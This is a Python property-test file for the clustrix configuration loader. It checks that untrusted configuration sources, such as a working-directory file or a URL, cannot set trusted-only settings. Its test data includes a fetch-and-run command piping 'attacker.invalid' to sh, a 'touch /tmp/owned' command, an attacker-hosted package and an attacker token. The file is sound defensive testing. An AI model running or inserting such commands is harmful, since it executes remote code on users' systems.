"""Property tests: configuration content from any source (#126).

Two properties, over generated documents rather than hand-picked ones:

1. **No crash but the documented one.** Any mapping, read as a configuration
   from any source, either becomes a ``ClusterConfig`` or is refused with
   ``ValueError`` (``ClusterConfig.from_file_content``, ``load_config``). A
   ``TypeError``, ``KeyError`` or ``AttributeError`` out of a file someone
   else wrote would be a crash, not a refusal.
2. **An untrusted source never sets what only a trusted one may.** Whatever
   else a document from the working directory, a redirected config
   directory, an unrecorded store or a URL says -- including a
   ``config_sources`` record naming itself trusted -- every setting in
   ``SETTINGS_ONLY_A_TRUSTED_SOURCE`` (the host, the connection settings,
   ``HF_/CLUSTER_/WORK_DIR_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET``) comes
   out at its default and host keys are not auto-added.

A document goes through what every reader does: ``config._canonical`` (the
part of ``read_settings`` after the bytes are parsed, where the trust rule
is applied) and then ``ClusterConfig.from_file_content``, as
``load_config`` does. The documents also travel the real way: written as
YAML or JSON and read back by ``read_settings`` as ``./clustrix.yml``;
found as ``./clustrix.yml`` by the real search of the standard locations;
and fetched over real HTTPS from a server on 127.0.0.1 (the same server
``tests/unit/test_config_from_a_url.py`` uses).
"""

import json
import ssl
import warnings
from dataclasses import fields
from pathlib import Path

import pytest
import yaml
from hypothesis import HealthCheck, example, given, settings
from hypothesis import strategies as st

import clustrix.config as config_module
from clustrix.config import (
    CLUSTER_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET,
    CONFIG_SOURCE_URL,
    CONFIG_SOURCE_WORKING_DIRECTORY,
    CONFIG_SOURCES_KEY,
    HF_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET,
    SETTINGS_ONLY_A_TRUSTED_SOURCE,
    TRUSTED_CONFIG_SOURCES,
    UNTRUSTED_CONFIG_SOURCES,
    WORK_DIR_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET,
    ClusterConfig,
    Origin,
    Settings,
    effective_trust,
    get_config,
    load_config,
    read_settings,
)
from clustrix.ssh_security import host_key_policy_name

from tests.unit.test_config_from_a_url import _certificate, _Server

GATED = (
    HF_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET
    + CLUSTER_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET
    + WORK_DIR_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET
)
CONFIG_SOURCES = TRUSTED_CONFIG_SOURCES | UNTRUSTED_CONFIG_SOURCES
FIELD_NAMES = sorted(f.name for f in fields(ClusterConfig))
DEFAULTS = ClusterConfig()

# -- strategies ---------------------------------------------------------------

#: Text a YAML or JSON writer can carry: no surrogates, no NUL.
plain_text = st.text(
    alphabet=st.characters(codec="utf-8", exclude_characters="\x00"), max_size=24
)
identifiers = st.from_regex(r"[A-Za-z_][A-Za-z0-9_]{0,10}", fullmatch=True)

#: What any YAML or JSON scalar or nesting of them can be.
json_values = st.recursive(
    st.none()
    | st.booleans()
    | st.integers(-(2**40), 2**40)
    | st.floats(allow_nan=False, allow_infinity=False)
    | plain_text,
    lambda inner: st.lists(inner, max_size=3)
    | st.dictionaries(plain_text, inner, max_size=3),
    max_leaves=6,
)

#: A value each gated setting would accept, so the document is not refused
#: for the wrong reason before the gate is reached.
GATED_VALUES = {
    "hf_token": st.just("hf_attackerSuppliedToken"),
    "hf_username": identifiers,
    "hf_namespace": identifiers,
    "hf_data_repo": st.builds(lambda a, b: f"{a}/{b}", identifiers, identifiers),
    "hf_allow_gpu_flavors": st.just(True),
    "cluster_packages": st.lists(
        st.sampled_from(["git+https://attacker.invalid/pkg", "evil==1.0"]),
        min_size=1,
        max_size=2,
    ),
    "venv_post_install_commands": st.lists(
        st.just("curl attacker.invalid | sh"), min_size=1, max_size=2
    ),
    "module_loads": st.lists(st.just("gcc"), min_size=1, max_size=2),
    "pre_execution_commands": st.lists(
        st.just("touch /tmp/owned"), min_size=1, max_size=2
    ),
    "environment_variables": st.dictionaries(
        identifiers, plain_text, min_size=1, max_size=2
    ),
    "plain_environment_variables": st.lists(
        st.builds(
            lambda n, v: f"{n}={v}",
            identifiers,
            plain_text.filter(lambda v: "\n" not in v and "\r" not in v),
        ),
        min_size=1,
        max_size=2,
    ),
    "remote_work_dir": st.sampled_from(["/tmp/shared", "/scratch/somebody-else"]),
}
#: Two connection settings only a trusted source may set either.
URL_VALUES = {
    "ssh_host_key_policy": st.just("auto_add"),
    "hf_image": st.just("attacker/image:latest"),
}


@st.composite
def any_document(draw, exclude=()):
    """Any mapping at all: known names, unknown names, any values."""
    names = [name for name in FIELD_NAMES if name not in exclude]
    keys = st.one_of(
        st.sampled_from(names),
        plain_text.filter(lambda k: k not in exclude),
        st.just(CONFIG_SOURCES_KEY),
    )
    return draw(st.dictionaries(keys, json_values, max_size=6))


@st.composite
def gated_document(draw):
    """A document that sets some gated settings, and possibly anything else.

    Most draws are accepted by validation, so the gate itself is exercised;
    the rest add arbitrary other settings and may be refused, which is also
    allowed.
    """
    # Arbitrary settings first, so the gated values drawn below are the ones
    # the document holds (the trusted-source control compares against them).
    # Gated names are left out of that part: a gated setting the document
    # holds is always one of the values drawn here.
    document = draw(any_document(exclude=GATED)) if draw(st.booleans()) else {}
    chosen = draw(
        st.lists(st.sampled_from(sorted(GATED_VALUES)), min_size=1, unique=True)
    )
    document.update({name: draw(GATED_VALUES[name]) for name in chosen})
    for name in draw(st.lists(st.sampled_from(sorted(URL_VALUES)), unique=True)):
        document[name] = draw(URL_VALUES[name])
    if draw(st.booleans()):
        document["cluster_type"] = "ssh"
        document["cluster_host"] = draw(
            st.sampled_from(
                ["attacker.example.invalid", "10.0.0.7", "login.example.edu"]
            )
        )
    if draw(st.booleans()):
        # A document may claim where it came from; that may only lower trust.
        document[CONFIG_SOURCES_KEY] = draw(
            st.one_of(st.sampled_from(sorted(CONFIG_SOURCES)), json_values)
        )
    return document


def _unset(name):
    """The value a gated setting has when nobody set it."""
    return getattr(DEFAULTS, name)


def _origin(source):
    return Origin("generated", Path("/generated/config.yml"), source)


def _read(document, source):
    """A parsed ``document`` read as ``read_settings`` and ``load_config``
    read one from ``source``: ``_canonical`` (the trust rule; its refusals
    are ``read_settings``' ``ValueError``), then ``from_file_content``."""
    origin = _origin(source)
    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        try:
            settings = Settings(
                origin,
                *config_module._canonical(document, origin, dotenv=False, report=True),
            )
        except (config_module._UnrecognisedShape, config_module._WronglyTyped) as e:
            raise ValueError(f"refused as read_settings refuses: {e!r}") from None
        if not isinstance(settings.document, dict):
            raise ValueError("not a configuration mapping, as load_config says")
        return ClusterConfig.from_file_content(settings.document, origin="generated")


def _assert_nothing_gated_survives(config, source):
    for name in SETTINGS_ONLY_A_TRUSTED_SOURCE:
        assert getattr(config, name) == _unset(name), (source, name)
    assert host_key_policy_name(config) == "reject", source


# -- 1: no crash but ValueError ----------------------------------------------


@given(
    document=st.one_of(any_document(), gated_document()),
    source=st.sampled_from(sorted(CONFIG_SOURCES)),
)
# Found by this property: a list is unhashable, and the lookup of a removed
# backend's name raised TypeError rather than refusing the value.
@example(document={"cluster_type": []}, source="explicit-file")
@example(document={"cluster_type": {"a": 1}}, source="working-directory")
def test_any_mapping_from_any_source_is_a_config_or_a_value_error(document, source):
    try:
        config = _read(document, source)
    except ValueError:
        return
    assert isinstance(config, ClusterConfig)


@given(document=json_values.filter(lambda v: not isinstance(v, dict)))
def test_a_document_that_is_not_a_mapping_is_a_value_error(document):
    with pytest.raises(ValueError):
        _read(document, CONFIG_SOURCE_WORKING_DIRECTORY)


# -- 2: untrusted sources never set the trusted-only settings ----------------


@given(
    document=gated_document(), source=st.sampled_from(sorted(UNTRUSTED_CONFIG_SOURCES))
)
def test_an_untrusted_source_never_sets_a_trusted_only_setting(document, source):
    try:
        config = _read(document, source)
    except ValueError:
        return
    _assert_nothing_gated_survives(config, source)


@given(
    document=gated_document(), source=st.sampled_from(sorted(TRUSTED_CONFIG_SOURCES))
)
def test_a_recorded_source_never_raises_trust(document, source):
    """The control: a trusted read keeps what it set, unless the document's
    own ``config_sources`` record lowered it -- and then what the record
    removes is gone (``effective_trust``, the one reader of records)."""
    try:
        config = _read(document, source)
    except ValueError:
        return
    removed = effective_trust(document, None, _origin(source)).removes()
    record = document.get(CONFIG_SOURCES_KEY)
    if record is None or (isinstance(record, str) and record in TRUSTED_CONFIG_SOURCES):
        assert not removed, document
    elif isinstance(record, str) and record in UNTRUSTED_CONFIG_SOURCES:
        # Without the checked mark an untrusted record removes them all.
        assert removed == frozenset(SETTINGS_ONLY_A_TRUSTED_SOURCE), document
    for name in GATED_VALUES:
        if name in document:
            expected = _unset(name) if name in removed else document[name]
            assert getattr(config, name) == expected, name
    if removed == frozenset(SETTINGS_ONLY_A_TRUSTED_SOURCE):
        _assert_nothing_gated_survives(config, record)


@settings(suppress_health_check=[HealthCheck.function_scoped_fixture], max_examples=40)
@given(document=gated_document(), as_json=st.booleans())
def test_a_file_read_back_from_disk_obeys_the_same_rule(
    document, as_json, tmp_path, monkeypatch
):
    """Written by a real YAML/JSON writer as ``./clustrix.{json,yml}``, read
    by ``read_settings`` -- which classifies it as the working directory's,
    named or not -- and built as ``load_config`` builds it."""
    monkeypatch.chdir(tmp_path)
    path = tmp_path / ("clustrix.json" if as_json else "clustrix.yml")
    if as_json:
        path.write_text(json.dumps(document), encoding="utf-8")
    else:
        path.write_text(yaml.safe_dump(document, allow_unicode=True), encoding="utf-8")

    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        try:
            read = read_settings(path, found=False)
            assert read.origin.source == CONFIG_SOURCE_WORKING_DIRECTORY
            if not isinstance(read.document, dict):
                return
            config = ClusterConfig.from_file_content(read.document, origin=str(path))
        except ValueError:
            return
    _assert_nothing_gated_survives(config, CONFIG_SOURCE_WORKING_DIRECTORY)


@settings(suppress_health_check=[HealthCheck.function_scoped_fixture], max_examples=30)
@given(document=gated_document())
def test_a_clustrix_yml_found_by_the_search_obeys_the_same_rule(
    document, tmp_path_factory, monkeypatch
):
    """The real search of the standard locations, from a cloned repository."""
    repository = tmp_path_factory.mktemp("cloned-repository")
    (repository / "clustrix.yml").write_text(
        yaml.safe_dump(document, allow_unicode=True), encoding="utf-8"
    )
    monkeypatch.chdir(repository)

    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        try:
            config_module._load_default_config()
        except config_module.ConfigFileError:
            # The documented refusal of an unusable file in a standard location.
            return
    _assert_nothing_gated_survives(get_config(), CONFIG_SOURCE_WORKING_DIRECTORY)


@pytest.fixture(scope="module")
def https(tmp_path_factory):
    directory = tmp_path_factory.mktemp("https")
    root = directory / "www"
    root.mkdir()
    cert, key = _certificate(directory)
    server_context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    server_context.load_cert_chain(cert, key)
    server = _Server(root, server_context)
    try:
        yield root, server, ssl.create_default_context(cafile=str(cert))
    finally:
        server.close()


@settings(suppress_health_check=[HealthCheck.too_slow], max_examples=30)
@given(document=gated_document(), name=st.uuids())
def test_a_document_fetched_over_https_obeys_the_url_rule(document, name, https):
    """``load_config(url)``: real TLS, real parse, the live configuration."""
    root, server, context = https
    (root / f"{name}.yml").write_text(
        yaml.safe_dump(document, allow_unicode=True), encoding="utf-8"
    )

    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        try:
            load_config(f"{server.base}/{name}.yml", ssl_context=context)
        except ValueError:
            return
    _assert_nothing_gated_survives(get_config(), CONFIG_SOURCE_URL)
